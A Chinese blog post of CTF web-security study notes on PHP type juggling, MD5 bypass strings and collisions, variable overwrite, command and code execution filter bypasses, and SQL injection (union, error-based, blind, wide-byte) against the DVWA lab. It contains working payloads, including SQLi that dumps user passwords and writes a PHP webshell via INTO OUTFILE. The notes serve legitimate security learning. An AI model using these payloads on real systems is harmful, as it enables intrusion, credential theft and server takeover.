---
title: "ctfweb学习"
description: "CTF Web 学习笔记：PHP 弱类型、变量覆盖、命令执行、代码执行与 SQL 注入等基础知识点。"
pubDatetime: 2024-07-02T00:00:00+08:00
tags:
  - CTF
  - Web
  - PHP
draft: false
hideEditPost: true
---

## Web 学习

 

Wp-复现-总结。

Huntr.dev

[国内漏洞响应平台（SRC）导航 - 安全客，安全资讯平台 (anquanke.com)](https://www.anquanke.com/src)

跟踪前沿漏洞。

Php web语言

### 弱类型

 

![image-20240115092921765](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115092921765.png?imageMogr2/format/webp)

字符串与数字 == 比较时会先将字符串转化为数字，截断掉第一次出现字母的后续内容![image-20240115092958022](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115092958022.png?imageMogr2/format/webp)

 ![image-20240115093255362](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115093255362.png?imageMogr2/format/webp)

![image-20240115093259739](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115093259739.png?imageMogr2/format/webp)



字符串内容为科学计数法时，会将字符串内容转为整型比较。

这里0e123就是10的123次方，两个式子值均为零。

 

0就是位数，123是指数比如2e10指的是2*10的10次方，e是以10为底的底数。

![image-20240115093405996](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115093405996.png?imageMogr2/format/webp)

![image-20240115093918208](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115093918208.png?imageMogr2/format/webp)



Json_decode() 返回对象，message->key返回对象中key参数对应的值。

Message = {“key” : 0}

进阶

当输入0是fail，考虑数字爆破

从0开始爆破。

php中这个正确吗"00123abc" == 123

2023/11/14 22:06:31

在 PHP 中，"00123abc" == 123 是成立的。这是因为 PHP 在比较时会进行类型转换，将字符串转换为数字进行比较。在这种情况下，"00123abc" 会被解释为整数 123，因此它等于 123。

 

 ![image-20240115093931296](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115093931296.png?imageMogr2/format/webp)

 



 

哈希(md5)绕过问题

 ![image-20240115094009358](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115094009358.png?imageMogr2/format/webp)



1.数组绕过

2.哈希碰撞

3.0e科学计数法

s878926199a

0e545993274517709034328855841020

s155964671a

0e342768416822451524974117254469

s214587387a

0e848240448830537924465865611904

s214587387a

0e848240448830537924465865611904

 

 ![image-20240115094047152](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115094047152.png?imageMogr2/format/webp)



 

数组

A[] b[],哈希碰撞。 Md5(a[]) = NULL,数组中有值不同md5()也为null

 

数组传入多对值

 ![image-20240115094102994](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115094102994.png?imageMogr2/format/webp)

![image-20240115094109215](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115094109215.png?imageMogr2/format/webp)

 



也可以改键值

 

![image-20240115094142937](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115094142937.png?imageMogr2/format/webp)

 

传入参数顺序决定数组值顺序

 

 

 ![image-20240115094148363](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115094148363.png?imageMogr2/format/webp)

 

![image-20240115094224481](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115094224481.png?imageMogr2/format/webp)



当 $a = array(1, 2, 3);，将其转换为字符串 (string)$a，结果将是 "Array"。在 PHP 中，当一个数组被强制转换为字符串时，它的字符串表示形式将是 "Array"。

以下是示例代码：

phpCopy Code

$a = array(1, 2, 3);

$str = (string)$a;

 

echo $str; *//* *输出* *"Array"*

所以，(string)$a 将返回字符串 "Array"。

 

 

Hash碰撞

HEX样本A



d131dd02c5e6eec4693d9a0698aff95c
 2fcab58712467eab4004583eb8fb7f89
 55ad340609f4b30283e488832571415a
 085125e8f7cdc99fd91dbdf280373c5b
 d8823e3156348f5bae6dacd436c919c6
 dd53e2b487da03fd02396306d248cda0
 e99f33420f577ee8ce54b67080a80d1e
 c69821bcb6a8839396f9652b6ff72a70

d131dd02c5e6eec4693d9a0698aff95c
 2fcab50712467eab4004583eb8fb7f89
 55ad340609f4b30283e4888325f1415a
 085125e8f7cdc99fd91dbd7280373c5b
 d8823e3156348f5bae6dacd436c919c6
 dd53e23487da03fd02396306d248cda0
 e99f33420f577ee8ce54b67080280d1e
 c69821bcb6a8839396f965ab6ff72a70

两段数据的MD5均为：
 79054025255fb1a26e4bc422aef54eb4

HEX样本B



4dc968ff0ee35c209572d4777b721587
 d36fa7b21bdc56b74a3dc0783e7b9518
 afbfa200a8284bf36e8e4b55b35f4275
 93d849676da0d1555d8360fb5f07fea2

4dc968ff0ee35c209572d4777b721587
 d36fa7b21bdc56b74a3dc0783e7b9518
 afbfa202a8284bf36e8e4b55b35f4275
 93d849676da0d1d55d8360fb5f07fea2

两段数据的MD5均为：
 008ee33a9d58b51cfeb425b0959121c9

HEX样本C



0e306561559aa787d00bc6f70bbdfe34
 04cf03659e704f8534c00ffb659c4c87
 40cc942feb2da115a3f4155cbb860749
 7386656d7d1f34a42059d78f5a8dd1ef

0e306561559aa787d00bc6f70bbdfe34
 04cf03659e744f8534c00ffb659c4c87
 40cc942feb2da115a3f415dcbb860749
 7386656d7d1f34a42059d78f5a8dd1ef

两段数据的MD5均为：
 cee9a457e790cf20d4bdaa6d69f01e41



 作者：plus_Nt
 链接：https://www.jianshu.com/p/c9089fd5b1ba
 来源：简书
 著作权归作者所有。商业转载请联系作者获得授权，非商业转载请注明出处。

 

0x01.一次md5的加密

 

$a=$_GET['a'];

$b=$_GET['b'];

md5($a)==md5($b);

1

2

3

payload:

1.a[]=0&b[]=0

2.a=QNKCDZO&b=s878926199a

分享一些加密为0e开头的字符串

 

QNKCDZO 0e830400451993494058024219903391 

s878926199a 0e545993274517709034328855841020 

s155964671a 0e342768416822451524974117254469 

s214587387a 0e848240448830537924465865611904 

s214587387a 0e848240448830537924465865611904 

s878926199a 0e545993274517709034328855841020 

s1091221200a 0e940624217856561557816327384675 

s1885207154a 0e509367213418206700842008763514

240610708 0e462097431906509019562988736854

1

2

3

4

5

6

7

8

9

0x02.一次md5加密（与不加密的比较）

 

$a=$_GET['a'];

$a==md5($a);

1

2

payload:

a=0e215962017

md5(‘0e215962017’）=0e291242476940776845150308577824

 

0x03.两次md5加密为0e开头

 

md5(CbDLytmyGm2xQyaLNhWn)=0ec20b7c66cafbcc7d8e8481f0653d18

md5(md5(CbDLytmyGm2xQyaLNhWn))=0e3a5f2a80db371d4610b8f940d2

96af

770hQgrBOjrcqftrlaZk

md5(770hQgrBOjrcqftrlaZk)=0e689b4f703bdc753be7e27b45cb3625

md5(md5(770hQgrBOjrcqftrlaZk))=0e2756da68ef740fd8f5a5c26cc45064

7r4lGXCH2Ksu2JNT3BYM

md5(7r4lGXCH2Ksu2JNT3BYM)=0e269ab12da27d79a6626d91f34ae849

md5(md5(7r4lGXCH2Ksu2JNT3BYM))=0e48d320b2a97ab295f5c4694759889f

1

2

3

4

5

6

7

8

9

tips：若为强比较，那就只有尝试数组绕过了

————————————————

版权声明：本文为CSDN博主「早川秋zcq」的原创文章，遵循CC 4.0 BY-SA版权协议，转载请附上原文出处链接及本声明。

原文链接：https://blog.csdn.net/qq_53863234/article/details/120741685

 



### 变量覆盖问题

 ![image-20240115095022992](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115095022992.png?imageMogr2/format/webp)



常考函数，最后一个在>=5.4已经被剔除。

 ![image-20240115095035783](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115095035783.png?imageMogr2/format/webp)



Extract()将数组中的键值对取出作为对应的变量。

漏洞代码

 ![image-20240115095123676](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115095123676.png?imageMogr2/format/webp)

 



第6行定义了一个函数$d作为函数调用的函数名，

 

 ![image-20240115095356573](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115095356573.png?imageMogr2/format/webp)





Arr=d=system,d为动态函数调用，system为d的值

 

 ![image-20240115095402580](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115095402580.png?imageMogr2/format/webp)

?id=a[0]=s878926199a



### 命令执行

![image-20240115100249181](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100249181.png?imageMogr2/format/webp)



 

 ![image-20240115100315541](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100315541.png?imageMogr2/format/webp)



![image-20240115100320514](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100320514.png?imageMogr2/format/webp)

 

 

第一位为文件或目录，后面每三位表示对应的用户的权限。 r read w write x execute执行

 

![image-20240115100333592](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100333592.png?imageMogr2/format/webp)

 

 ![image-20240115100435588](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100435588.png?imageMogr2/format/webp)

![image-20240115100442058](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100442058.png?imageMogr2/format/webp)

 

 

 

利用文件写不死马

 

 

 ![image-20240115100456090](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100456090.png?imageMogr2/format/webp)



![image-20240115100524728](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100524728.png?imageMogr2/format/webp)

 

 

![image-20240115100547151](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100547151.png?imageMogr2/format/webp)

 

  ``键盘左上角

 ![image-20240115100605356](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100605356.png?imageMogr2/format/webp)

####   联合执行



![image-20240115100617836](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100617836.png?imageMogr2/format/webp)



![image-20240115100631560](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100631560.png?imageMogr2/format/webp)

​	

 

 

 

 

 

 

在Linux系统下，使用 & 符号可以将两个命令组合在一起，使得它们可以并行执行。具体含义如下：

- cmd1     & cmd2：表示同时执行 cmd1 和 cmd2，并且它们是并行执行的，即不需要等待 cmd1 执行完毕再执行 cmd2。

这种方式可以用于同时启动多个命令，提高命令执行的效率。通常在需要同时执行多个任务、或者某些任务之间相互独立时会用到这种方式。

如果你对Linux命令还有其他问题，或者需要了解更多信息，请随时告诉我。

 

 

 ![image-20240115100648725](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100648725.png?imageMogr2/format/webp)



![image-20240115100701350](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100701350.png?imageMogr2/format/webp)



![image-20240115100706460](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100706460.png?imageMogr2/format/webp)



这里不知道原理，把反弹shell放到txt文件中，通过|执行txt命令，来解决直接执行不成的问题

 ![image-20240115100815670](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100815670.png?imageMogr2/format/webp)

 

 ![image-20240115100841883](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100841883.png?imageMogr2/format/webp)

 

 ![image-20240115100850560](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100850560.png?imageMogr2/format/webp)

 

 



 ![image-20240115100857409](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115100857409.png?imageMogr2/format/webp)

 

#### bypass

1.过滤空格

![image-20240115102317475](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115102317475.png?imageMogr2/format/webp)

${IFS}

{tac,fla*}

$IFS$9

python特性



![image-20240115102604171](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115102604171.png?imageMogr2/format/webp)

替换+

![image-20240115102642263](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115102642263.png?imageMogr2/format/webp)

![image-20240115103000243](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115103000243.png?imageMogr2/format/webp)



cat fla[a-z].php 匹配

cat fla{a-z}.php 包含的字母都执行一编。

*任意长度任意，?指定长度任意

内联执行

cat `ls | grep fla` (反引号引起来)

![image-20240115104120606](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115104120606.png?imageMogr2/format/webp)



cat $(ls | grep fla)

变量拼接

![image-20240115104312466](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115104312466.png?imageMogr2/format/webp)



### 代码执行漏洞

![image-20240115104359628](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115104359628.png?imageMogr2/format/webp)

![image-20240115104533543](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115104533543.png?imageMogr2/format/webp)



#### 取反异或无字母

1.异或

(%8f%97%8f%96%91%99%90^%ff%ff%ff%ff%ff%ff%ff)();



![image-20240115110800938](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115110800938.png?imageMogr2/format/webp)

2.取反

过滤一堆东西

![image-20240115111043813](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115111043813.png?imageMogr2/format/webp)



```
?code=?><?=`/???/???%20*`;
<？短标签
= 意思是echo
``括起来返回结果
/???/???/ *
匹配
/bin/cat flag.php
```

![image-20240115111253054](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115111253054.png?imageMogr2/format/webp)



![image-20240115111754217](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115111754217.png?imageMogr2/format/webp)

#### create_function

![image-20240115112556143](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115112556143.png?imageMogr2/format/webp)



![image-20240115112625359](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115112625359.png?imageMogr2/format/webp)

![image-20240115112743766](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115112743766.png?imageMogr2/format/webp)

### sqli



#### 读文件写文件

7、读文件

输入1' union select 1,load_file('C:/Windows/win.ini')#



8、写webshell

输入1' union select 1,'<?php assert($_POST[a]);?>' into outfile 'C:/phpstudy_pro/WWW/DVWA/hackable/uploads/sh.php'#

或者1' union select 1,0x3c3f7068702061737365727428245f504f53545b615d293b3f3e into outfile 'C:/phpstudy_pro/WWW/DVWA/hackable/uploads/sh.php'#

一开始报错
————————————————
版权声明：本文为CSDN博主「仙女象」的原创文章，遵循CC 4.0 BY-SA版权协议，转载请附上原文出处链接及本声明。
原文链接：https://blog.csdn.net/elephantxiang/article/details/112853149





#### 联合查询注入

![image-20240115142223854](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115142223854.png?imageMogr2/format/webp)



字符型or数字型

参数是否被单引号包裹

测试

![image-20240115142517695](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115142517695.png?imageMogr2/format/webp)

```
1‘ and 1=2 and '1' = '2
```

![image-20240115142701983](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115142701983.png?imageMogr2/format/webp)



![image-20240115142948257](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115142948257.png?imageMogr2/format/webp)

```
1' and 1=2 or 1=1 order by 1 #
```



![image-20240115143006736](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115143006736.png?imageMogr2/format/webp)

--也可以注释

![image-20240115143455363](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115143455363.png?imageMogr2/format/webp)

order by 指的是以select的第几个参数去排序，确定查询字段个数。

![image-20240115143625413](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115143625413.png?imageMogr2/format/webp)



limit字段数确定字段数待学习



union查询

![image-20240115143929504](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115143929504.png?imageMogr2/format/webp)



![image-20240115144136955](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115144136955.png?imageMogr2/format/webp)



```
1' and 1=2 union select 1,2 #

1' and 1=2 union select 1,group_concat(schema_name) from information_schema.schemata #

```





获取所有数据库名

```sql
1' and 1=2 union select 1,group_concat(schema_name) from information_schema.schemata #

```

![image-20240115144224890](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115144224890.png?imageMogr2/format/webp)



![image-20240115144502406](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115144502406.png?imageMogr2/format/webp)



```
1' and 1=2 union select 1,group_concat(schema_name) from information_schema.schemata #


mid((select schema_name from information_schema.schemata limit 0,1),1,1)

if((mid((select schema_name from infOrmation_schema.schemata limit 0,1),2,1) = 'n'),exp(1111111),1)

select table_name from information_schema.tables where table_schema=database() limit 0,1

if((mid((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1) = 'n'),exp(1111111),1)

if((mid((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1) = 'n'),exp(1111111),1)


1' and 1=2 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database() #

select table_name from information_schema.tables where table_schema=database() limit 0,1


用实际要加引号

table_schema = 'destoon'
SELECT * FROM users WHERE id=1||updatexml(1,concat(0x7e,(select table_name from information_schema.tables where table_schema = 'day1' limit 0,1),0x7e),1)

1' union select 1,group_concat(column_name) from information_schema.columns where table_name='users' #


group_concat(),将一数列的显示结果一横行显示
```





![image-20240115144828555](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115144828555.png?imageMogr2/format/webp)



1' union select 1,group_concat(column_name) from information_schema.columns where table_name='users' #



![image-20240115145023517](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115145023517.png?imageMogr2/format/webp)

 

 禁用group_concat() limit 0,1;0代表显示从第0行开始，一共显示1行的数据



查询数据

```
1' and 1=2 or 1=1 union select group_concat(user_id,first_name,last_name),group_concat(password) from users #

跨库查询
users改为数据库名.表名

```



```
SELECT column_name FROM database_name.table_name WHERE condition;

跨库查询

```

![image-20240115150210506](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115150210506.png?imageMogr2/format/webp)



![image-20240115164011280](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115164011280.png?imageMogr2/format/webp)





#### mysql基础



![image-20240115150259880](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115150259880.png?imageMogr2/format/webp)



![image-20240115151135003](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115151135003.png?imageMogr2/format/webp)

![image-20240115151233439](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115151233439.png?imageMogr2/format/webp)



![image-20240115151258291](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115151258291.png?imageMogr2/format/webp)



![image-20240115151318817](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115151318817.png?imageMogr2/format/webp)



![image-20240115151334307](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115151334307.png?imageMogr2/format/webp)

dvwa靶场搭建

![image-20240115152907464](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115152907464.png?imageMogr2/format/webp)

#### 报错注入

![image-20240115153044372](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115153044372.png?imageMogr2/format/webp)



![image-20240115154601159](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115154601159.png?imageMogr2/format/webp)

![image-20240115154650316](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115154650316.png?imageMogr2/format/webp)



```
updatexml(1,concat(0x7e,(select user()),0x7e),1)
```

![image-20240115154755685](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115154755685.png?imageMogr2/format/webp)

![image-20240115162043364](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115162043364.png?imageMogr2/format/webp)



extractvalue()平替updatexml

![image-20240115164046786](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115164046786.png?imageMogr2/format/webp)





位数不够时截取获得

substr(data,20)，从第几位开始截取



```
1' and updatexml(1,concat(0x7e,(select group_concat(first_name) from users),0x7e),1) #


1' and updatexml(1,concat(0x7e,(select substr(user(),5)),0x7e),1)  #

从第5位开始显示，
substr 包起来select后的内容


select group_concat(user_id,first_name,last_name),group_concat(password) from users #


1' and updatexml(1,concat(0x7e,(select group_concat(user_id,first_name,last_name),group_concat(password) from users #),0x7e),1)  #

```

sqlmap



![image-20240115165447149](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115165447149.png?imageMogr2/format/webp)







####  布尔盲注

![image-20240115171149382](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115171149382.png?imageMogr2/format/webp)



![image-20240115214333196](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115214333196.png?imageMogr2/format/webp)



第一个开始第一位

![image-20240115214447893](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115214447893.png?imageMogr2/format/webp)



第二位





![image-20240115214718759](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240115214718759.png?imageMogr2/format/webp)



![image-20240116100546179](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116100546179.png?imageMogr2/format/webp)





逗号绕过



![image-20240116100638855](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116100638855.png?imageMogr2/format/webp)



mid() 平替substr()

![image-20240116102019738](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116102019738.png?imageMogr2/format/webp)





![image-20240116102054498](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116102054498.png?imageMogr2/format/webp)



right() 配合ascii()函数使用，ascii()字符串会返回第一个字符的ascii内容

1.可按位爆破2.爆破数字简单3，可二分爆破4排除特殊字符干扰

![image-20240116102736173](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116102736173.png?imageMogr2/format/webp)



left()，

![image-20240116103150970](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116103150970.png?imageMogr2/format/webp)



left配合reverse配合ascii







![image-20240116103253863](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116103253863.png?imageMogr2/format/webp)



![image-20240116104152586](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116104152586.png?imageMogr2/format/webp)



利用trim较为麻烦复杂

遍历第一条语句找到两个答案，再利用第二条语句排除

最后再次trim(leading 'aI')进行下一位的遍历

*后面填坑*



![image-20240116104441805](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116104441805.png?imageMogr2/format/webp)

似乎有个=替换这里没有讲解，

无 % like = =

有%相当于*



![image-20240116104859738](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116104859738.png?imageMogr2/format/webp)



不太懂

![image-20240116105109186](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116105109186.png?imageMogr2/format/webp)



![image-20240116105208942](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116105208942.png?imageMogr2/format/webp)

between i and i 替换=

![image-20240116105332155](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116105332155.png?imageMogr2/format/webp)

in（）只能匹配集合元素字符，如果要单个检测记得截取





![image-20240116105424862](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116105424862.png?imageMogr2/format/webp)



去解决一些不能用注释符闭合的问题

![image-20240116105836503](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116105836503.png?imageMogr2/format/webp)



^也可也转为=

![image-20240116105951766](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116105951766.png?imageMogr2/format/webp)



=也可以转换为- + 根据结果来判断



#### 延时注入

case when

![image-20240116110311703](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116110311703.png?imageMogr2/format/webp)



![image-20240116110331146](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116110331146.png?imageMogr2/format/webp)



![image-20240116110627752](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116110627752.png?imageMogr2/format/webp)



![image-20240116110654773](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116110654773.png?imageMogr2/format/webp)



![image-20240116110738855](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116110738855.png?imageMogr2/format/webp)



![image-20240116110745528](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116110745528.png?imageMogr2/format/webp)





![image-20240116110823143](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116110823143.png?imageMogr2/format/webp)



![image-20240116110839452](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116110839452.png?imageMogr2/format/webp)



#### 报错盲注

![image-20240116111154057](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116111154057.png?imageMogr2/format/webp)



![image-20240116111320975](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116111320975.png?imageMogr2/format/webp)



![image-20240116111419006](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116111419006.png?imageMogr2/format/webp)







![image-20240116111509605](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240116111509605.png?imageMogr2/format/webp)



cot(0);

1/0

exp(5000);



宽字节注入补充



www.cnblogs.com/02SWD/p/15836051.html







#### 宽字节注入

1. 前置知识

- 宽字节注入应用背景：

  - 在php中存在一个addslashes()函数。
  - 该函数的作用：
    - 在预定义字符（预定义字符包括：单引号、双引号、反斜杠、NULL）之前添加反斜杠进行转义，并返回处理完毕后的字符串。
    - 所谓的转义是指：预定义字符在加上反斜线之后，就已经不具备其原有的语法功能了（即：预定义字符就仅仅是一个普通的字符串了）
  - 该函数经常用于处理由 GET、POST 和 COOKIE 三种方式接收的数据，以便规范用户的输入，预防sql注入。

- 宽字节注入原理：

  - 在使用PHP连接MySQL的时候，当设置“set character_set_client = gbk”时会导致一个编码转换的问题，也就是我们熟悉的宽字节注入，当存在宽字节注入的时候，注入参数里带入％DF％27，即可把（％5C）吃掉，举个例子。

  ```url
  http://www.nicai.com/index.php?id=1
  ```

  - 当提交

     

    ?id=1' and 1=1%23

     

    时，MySQL运行的SQL语句为

    - **select \* from user where id ='1\' and 1=1#'**

  - 很明显这是没有注入成功的，而当我们提交

     

    id=1%df' and 1=1%23

     

    时，MySQL运行的SQL语句就变为了

    - **select \* from user where id ='1運' and 1=1#'**

  - 逃逸成功！！！

  - 我们这里的宽字节注入是利用MySQL的一个特性，MySQL在使用GBK编码的时候，由于GBK是多字节编码，会认为两个字节代表一个汉字（前一个ASCII码要大于128，才到汉字的范围），所以％DF和后面的\也就是％5c中变成了一个汉字“運”，从而使单引号逃逸了出来。

2. 注入流程

- 当我们使用宽字节把转义绕过之后，剩下的操作其实就和联合注入相同了

1. 判断注入点
2. 判断当前注入点所查询的字段数
3. 确定显示位
4. 查询当前数据库的版本、当前登录的用户、当前数据库名
5. 查询mysql中所有的数据库名
6. 查询数据库中所有的表名
7. 查寻表中所有的字段名
8. 查询flag
